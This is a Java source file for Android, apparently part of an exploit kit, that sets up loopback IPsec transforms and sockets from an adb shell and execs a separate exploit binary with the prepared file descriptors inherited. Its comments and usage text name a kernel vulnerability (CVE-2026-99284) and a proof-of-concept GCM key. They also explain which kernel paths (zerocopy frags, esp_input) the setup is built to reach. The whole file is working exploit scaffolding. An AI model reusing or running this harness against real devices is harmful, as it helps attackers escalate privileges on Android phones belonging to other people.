package com.weback.ipsec;

import android.content.Context;
import android.net.IpSecAlgorithm;
import android.net.IpSecManager;
import android.net.IpSecTransform;
import android.system.Os;
import android.system.OsConstants;

import java.io.FileDescriptor;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.net.InetAddress;
import java.net.InetSocketAddress;
import java.net.DatagramSocket;
import java.security.SecureRandom;

/**
 * IpsecSetup: sets up the loopback IPsec transport the same way the original
 * APK activities do, from an adb shell (uid 2000) via app_process, then execs
 * a command with the IPsec file descriptors inherited (CLOEXEC cleared).
 *
 * Modes:
 *   99284: openUdpEncapsulationSocket(45000), plain sender socket (port
 *          reserved then closed so the standalone exploit can rebind it),
 *          inbound data socket with applyTransportModeTransform(DIRECTION_IN),
 *          AES-256-CBC (32 byte key, random or --key-hex).
 *   43503: openUdpEncapsulationSocket() (ephemeral port), AES-GCM rfc4106
 *          AUTH_CRYPT with the fixed 20 byte GRO_KEY (16 key + 4 salt),
 *          truncation 128 bits, no data socket, no applied transform
 *          (exactly what DirtyCloneActivity.newSa() does).
 *
 * Output: one machine readable line on stdout:
 *   IPSEC mode=99284 encap_fd=N encap_port=N sender_port=N data_fd=N inner_port=N spi=0xNNNNNNNN key=HEX
 *   IPSEC mode=43503 encap_fd=N encap_port=N sender_port=N spi=0xNNNNNNNN
 * then the given command is exec'd (fds stay open across the exec), or, with
 * no command, the process sleeps forever holding the SA objects alive.
 */
public final class IpsecSetup {

    /* SHIFT_KEY_POC!!! + cafebabe, must match gro_iv_tab.h / the app. */
    private static final byte[] GRO_KEY = new byte[] {
            0x53, 0x48, 0x49, 0x46, 0x54, 0x5f, 0x4b, 0x45, 0x59, 0x5f,
            0x50, 0x4f, 0x43, 0x21, 0x21, 0x21,
            (byte) 0xca, (byte) 0xfe, (byte) 0xba, (byte) 0xbe
    };

    private static IpSecTransform sTransform99284;
    private static IpSecTransform sTransform43503;
    private static IpSecManager.SecurityParameterIndex sSpi;
    private static IpSecManager.UdpEncapsulationSocket sEncap;
    private static FileDescriptor sDataFd;

    private IpsecSetup() {}

    private static Context systemContext() throws Exception {
        /* ActivityThread.systemMain() constructs a Handler, which needs a
         * prepared main looper (app_process does not set one up for us). */
        android.os.Looper.prepareMainLooper();
        Class<?> at = Class.forName("android.app.ActivityThread");
        Method systemMain = at.getDeclaredMethod("systemMain");
        systemMain.setAccessible(true);
        Object thread = systemMain.invoke(null);
        Method getSystemContext = at.getDeclaredMethod("getSystemContext");
        getSystemContext.setAccessible(true);
        return (Context) getSystemContext.invoke(thread);
    }

    private static int fdOf(FileDescriptor fd) throws Exception {
        for (String name : new String[] {"descriptor", "fd"}) {
            try {
                Field f = FileDescriptor.class.getDeclaredField(name);
                f.setAccessible(true);
                return f.getInt(fd);
            } catch (NoSuchFieldException ignored) {
            }
        }
        throw new IllegalStateException("cannot get int fd from FileDescriptor");
    }

    /* The standalone exploit never owns the encap fd, so the NAT-T receive
     * endpoint must be registered here. Without UDP_ENCAP_ESPINUDP on the
     * encap socket the kernel will not decapsulate inbound ESP-in-UDP and
     * the crafted datagram is delivered as plain UDP. */
    private static void setEspEncap(FileDescriptor fd) throws Exception {
        Os.setsockoptInt(fd, 17 /* IPPROTO_UDP */, 100 /* UDP_ENCAP */,
                2 /* UDP_ENCAP_ESPINUDP */);
        System.out.println("IPSECDBG encap espinudp registered");
    }

    /* openUdpEncapsulationSocket() only ever returns AF_INET sockets, but the
     * SA destination here is ::1.  Open a real encapsulation socket resource
     * (so the service-side record exists) and then point the client object's
     * fd/port fields at our own AF_INET6 encap socket via reflection. */
    private static IpSecManager.UdpEncapsulationSocket wrapV6Encap(
            IpSecManager ipsec, FileDescriptor fd, int port) throws Exception {
        IpSecManager.UdpEncapsulationSocket s = ipsec.openUdpEncapsulationSocket();
        Class<?> cls = s.getClass();
        for (java.lang.reflect.Field f : cls.getDeclaredFields()) {
            f.setAccessible(true);
            Object v = f.get(s);
            System.out.println("IPSECDBG encap field " + f.getName()
                    + " type=" + f.getType().getSimpleName()
                    + " value=" + (v == null ? "null" : v.toString()));
            if (f.getType() == FileDescriptor.class) {
                f.set(s, fd);
            } else if (f.getType() == int.class && !f.getName().equals("mResourceId")) {
                f.setInt(s, port);
            }
        }
        return s;
    }

    private static void clearCloexec(FileDescriptor fd) throws Exception {
        int raw = fdOf(fd);
        int flags = Os.fcntlInt(fd, OsConstants.F_GETFD, 0);
        if ((flags & OsConstants.FD_CLOEXEC) != 0) {
            Os.fcntlInt(fd, OsConstants.F_SETFD, flags & ~OsConstants.FD_CLOEXEC);
        }
        System.out.println("IPSECDBG fd=" + raw + " cloexec_cleared=" + ((flags & OsConstants.FD_CLOEXEC) != 0));
    }

    private static String hex(byte[] b) {
        StringBuilder sb = new StringBuilder(b.length * 2);
        for (byte x : b) sb.append(String.format("%02x", x));
        return sb.toString();
    }

    private static byte[] unhex(String s) {
        if ((s.length() % 2) != 0) throw new IllegalArgumentException("bad hex length");
        byte[] out = new byte[s.length() / 2];
        for (int i = 0; i < out.length; i++) {
            out[i] = (byte) Integer.parseInt(s.substring(i * 2, i * 2 + 2), 16);
        }
        return out;
    }

    private static void usage() {
        System.out.println("usage: app_process / com.weback.ipsec.IpsecSetup --mode 99284|43503 [options] [-- command args...]");
        System.out.println("  --mode 99284    AES-256-CBC transport for the CVE-2026-99284 exploit");
        System.out.println("  --mode 43503    AES-GCM rfc4106 transport with the fixed GRO key");
        System.out.println("  --encap-port N  99284 only: encapsulation port (default 45000)");
        System.out.println("  --key-hex HEX   99284 only: 64 hex chars (32 byte AES key); random if absent");
        System.out.println("  --              everything after this is exec'd with the fds inherited");
        System.out.println("  with no command the process sleeps forever holding the SA open");
    }

    public static void main(String[] args) {
        try {
            run(args);
        } catch (Throwable t) {
            System.out.println("IPSEC error=" + t.getClass().getSimpleName()
                    + " msg=" + String.valueOf(t.getMessage()).replace(' ', '_'));
            t.printStackTrace();
            System.exit(1);
        }
    }

    private static void run(String[] args) throws Exception {
        String mode = null;
        int encapPort = 45000;
        boolean v6 = false;
        byte[] key99284 = null;
        int dashdash = -1;
        for (int i = 0; i < args.length; i++) {
            if (args[i].equals("--")) { dashdash = i; break; }
            if (args[i].equals("--mode") && i + 1 < args.length) mode = args[++i];
            else if (args[i].equals("--encap-port") && i + 1 < args.length) encapPort = Integer.parseInt(args[++i]);
            else if (args[i].equals("--key-hex") && i + 1 < args.length) key99284 = unhex(args[++i]);
            else if (args[i].equals("--v6")) v6 = true;
            else if (args[i].equals("--help") || args[i].equals("-h")) { usage(); return; }
            else { usage(); System.exit(2); }
        }
        if (mode == null) { usage(); System.exit(2); }

        Context ctx = systemContext();
        IpSecManager ipsec = (IpSecManager) ctx.getSystemService(Context.IPSEC_SERVICE);
        if (ipsec == null) throw new IllegalStateException("IpSecManager unavailable");
        InetAddress lo = InetAddress.getByName("127.0.0.1");

        if ("99284".equals(mode)) {
            /* Plain UDP sender: reserve an ephemeral source port for the SA
             * template, then close it so the standalone exploit binary can
             * bind the same port itself (it creates its own sender socket). */
            FileDescriptor senderFd = Os.socket(OsConstants.AF_INET, OsConstants.SOCK_DGRAM, 0);
            Os.setsockoptInt(senderFd, OsConstants.SOL_SOCKET, OsConstants.SO_REUSEADDR, 1);
            Os.bind(senderFd, new InetSocketAddress(lo, 0));
            int senderPort = ((InetSocketAddress) Os.getsockname(senderFd)).getPort();

            sEncap = ipsec.openUdpEncapsulationSocket(encapPort);
            setEspEncap(sEncap.getFileDescriptor());
            /* Sender socket is closed, not inherited: exp99284 binds the port. */

            FileDescriptor dataFd = Os.socket(OsConstants.AF_INET, OsConstants.SOCK_DGRAM, 0);
            Os.setsockoptInt(dataFd, OsConstants.SOL_SOCKET, OsConstants.SO_REUSEADDR, 1);
            Os.bind(dataFd, new InetSocketAddress(lo, 0));
            int innerPort = ((InetSocketAddress) Os.getsockname(dataFd)).getPort();

            sSpi = ipsec.allocateSecurityParameterIndex(lo);
            if (key99284 == null) {
                key99284 = new byte[32];
                new SecureRandom().nextBytes(key99284);
            }
            sTransform99284 = new IpSecTransform.Builder(ctx)
                    .setEncryption(new IpSecAlgorithm(IpSecAlgorithm.CRYPT_AES_CBC, key99284))
                    .setIpv4Encapsulation(sEncap, senderPort)
                    .buildTransportModeTransform(lo, sSpi);
            ipsec.applyTransportModeTransform(dataFd, IpSecManager.DIRECTION_IN, sTransform99284);
            sDataFd = dataFd;

            clearCloexec(sEncap.getFileDescriptor());
            clearCloexec(dataFd);
            /* Sender socket is closed, not inherited: exp99284 binds the port. */
            Os.close(senderFd);

            System.out.println("IPSEC mode=99284 encap_fd=" + fdOf(sEncap.getFileDescriptor())
                    + " encap_port=" + sEncap.getPort()
                    + " sender_port=" + senderPort
                    + " data_fd=" + fdOf(dataFd)
                    + " inner_port=" + innerPort
                    + " spi=0x" + String.format("%08x", sSpi.getSpi())
                    + " key=" + hex(key99284));
        } else if ("43503".equals(mode)) {
            if (v6) {
                /* IPv6 variant: lo has NETIF_F_IPV6_CSUM, so UDP over ::1
                 * gets CHECKSUM_PARTIAL and the MSG_ZEROCOPY zerocopy branch
                 * in __ip6_append_data engages (zero-copy user-page frags,
                 * never marked SKBFL_SHARED_FRAG). The IPv4 path on lo has
                 * no checksum offload, so zerocopy can never engage there,
                 * and splice(2) frags are marked shared on this kernel
                 * (HexRabbit b54edf1), forcing skb_cow_data in esp_input.
                 * The encap socket is our own AF_INET6 socket: the receive
                 * side only needs UDP_ENCAP_ESPINUDP registered on a UDP
                 * socket bound to ::1. The SA still needs an encapsulation
                 * template: xfrm_input rejects inbound packets with
                 * XfrmInStateMismatch when (x->encap ? encap_type : 0) !=
                 * UDP_ENCAP_ESPINUDP, so the template must exist even for a
                 * receive-only SA. openUdpEncapsulationSocket() hands us a
                 * throwaway IPv4 socket purely to satisfy the builder API;
                 * decapsulation happens on our ::1 socket. */
                InetAddress lo6 = InetAddress.getByName("::1");
                FileDescriptor encapFd = Os.socket(
                        OsConstants.AF_INET6, OsConstants.SOCK_DGRAM, 0);
                Os.bind(encapFd, new InetSocketAddress(lo6, 0));
                setEspEncap(encapFd);
                int encapPort6 = ((InetSocketAddress) Os.getsockname(encapFd)).getPort();
                sSpi = ipsec.allocateSecurityParameterIndex(lo6);
                int senderPort;
                try (DatagramSocket s = new DatagramSocket()) {
                    senderPort = s.getLocalPort();
                }
                sEncap = wrapV6Encap(ipsec, encapFd, encapPort6);
                sTransform43503 = new IpSecTransform.Builder(ctx)
                        .setAuthenticatedEncryption(new IpSecAlgorithm(
                                IpSecAlgorithm.AUTH_CRYPT_AES_GCM, GRO_KEY, 128))
                        .setIpv4Encapsulation(sEncap, encapPort6)
                        .buildTransportModeTransform(lo6, sSpi);
                clearCloexec(encapFd);
                System.out.println("IPSEC mode=43503 encap_fd=" + fdOf(encapFd)
                        + " encap_port=" + encapPort6
                        + " sender_port=" + senderPort
                        + " spi=0x" + String.format("%08x", sSpi.getSpi())
                        + " key=" + hex(GRO_KEY));
            } else {
            sEncap = ipsec.openUdpEncapsulationSocket();
            setEspEncap(sEncap.getFileDescriptor());
            sSpi = ipsec.allocateSecurityParameterIndex(lo);
            int senderPort;
            try (DatagramSocket s = new DatagramSocket()) {
                senderPort = s.getLocalPort();
            }
            sTransform43503 = new IpSecTransform.Builder(ctx)
                    .setAuthenticatedEncryption(new IpSecAlgorithm(
                            IpSecAlgorithm.AUTH_CRYPT_AES_GCM, GRO_KEY, 128))
                    .setIpv4Encapsulation(sEncap, senderPort)
                    .buildTransportModeTransform(lo, sSpi);

            clearCloexec(sEncap.getFileDescriptor());

            System.out.println("IPSEC mode=43503 encap_fd=" + fdOf(sEncap.getFileDescriptor())
                    + " encap_port=" + sEncap.getPort()
                    + " sender_port=" + senderPort
                    + " spi=0x" + String.format("%08x", sSpi.getSpi())
                    + " key=" + hex(GRO_KEY));
            }
        } else {
            usage();
            System.exit(2);
            return;
        }

        if (dashdash >= 0 && dashdash + 1 < args.length) {
            String[] cmd = new String[args.length - dashdash - 1];
            System.arraycopy(args, dashdash + 1, cmd, 0, cmd.length);
            String[] env = new String[] {
                    "PATH=/system/bin:/vendor/bin:/data/local/tmp",
                    "HOME=/data/local/tmp"
            };
            Os.execve(cmd[0], cmd, env);
            return; /* not reached on success */
        }
        /* No command: hold the SA objects alive forever (GC of the transform
         * or encapsulation socket would tear the SA down). */
        while (true) {
            try { Thread.sleep(3600000L); } catch (InterruptedException ignored) {}
        }
    }
}
